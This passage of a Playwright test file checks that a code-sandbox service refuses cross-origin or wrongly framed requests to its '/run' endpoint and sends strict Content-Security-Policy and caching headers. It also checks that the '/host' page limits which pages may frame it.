    expect((await request.get(`${SANDBOX}/run`)).status()).toBe(405);
    // No browser headers at all, another site's page, a top-level navigation: all refused.
    expect((await request.post(`${SANDBOX}/run`, body)).status()).toBe(403);
    expect((await request.post(`${SANDBOX}/run`, { ...body, headers: { Origin: "https://evil.example" } })).status()).toBe(403);
    expect((await request.post(`${SANDBOX}/run`, { ...body, headers: { Origin: "null" } })).status()).toBe(403);
    expect((await request.post(`${SANDBOX}/run`, { ...body, headers: { "sec-fetch-site": "cross-site", "sec-fetch-dest": "iframe" } })).status()).toBe(403);
    expect((await request.post(`${SANDBOX}/run`, { ...body, headers: { "sec-fetch-site": "same-site", "sec-fetch-dest": "iframe" } })).status()).toBe(403);
    expect((await request.post(`${SANDBOX}/run`, { ...body, headers: { "sec-fetch-site": "same-origin", "sec-fetch-dest": "document" } })).status()).toBe(403);
    expect((await request.post(`${SANDBOX}/run`, { ...body, headers: { "sec-fetch-site": "cross-site", "sec-fetch-dest": "iframe", Origin: SANDBOX } })).status()).toBe(403);
    // A browser without Sec-Fetch headers: the Origin header decides.
    expect((await request.post(`${SANDBOX}/run`, { ...body, headers: { Origin: SANDBOX } })).status()).toBe(200);
    const ok = await request.post(`${SANDBOX}/run`, { ...body, headers: { "sec-fetch-site": "same-origin", "sec-fetch-dest": "iframe" } });
    expect(ok.status()).toBe(200);
    const csp = ok.headers()["content-security-policy"] ?? "";
    for (const part of ["default-src 'none'", "connect-src 'none'", "frame-src 'none'", "form-action 'none'", "base-uri 'none'", "sandbox allow-scripts"]) {
      expect(csp, part).toContain(part);
    }
    expect(csp).not.toContain("https:;");
    expect(csp).not.toContain("unsafe-eval");
    expect(ok.headers()["cache-control"]).toBe("no-store");
    const big = await request.post(`${SANDBOX}/run`, { form: { doc: JSON.stringify({ html: "x".repeat(4_100_000) }) }, headers: { Origin: SANDBOX } });
    expect(big.status()).toBe(413);
    expect((await request.post(`${SANDBOX}/run`, { form: { doc: "{not json" }, headers: { Origin: SANDBOX } })).status()).toBe(400);
  });

  test("/host frames /run only and lists who may frame it", async ({ request }) => {
    const response = await request.get(`${SANDBOX}/host`);
    expect(response.status()).toBe(200);
    const csp = response.headers()["content-security-policy"] ?? "";
    expect(csp).toContain(`frame-src ${SANDBOX}/run`);
    expect(csp).toContain(`form-action ${SANDBOX}/run`);
    expect(csp).toContain(`script-src ${SANDBOX}/host.js`);
    expect(csp).toContain("frame-ancestors 'self' https://emasteryacademy.com");
    expect(response.headers()["x-content-type-options"]).toBe("nosniff");
    expect((await request.get(`${SANDBOX}/`)).status()).toBe(404);
    expect((await request.get(`${SANDBOX}/anything`)).status()).toBe(404);
  });
});
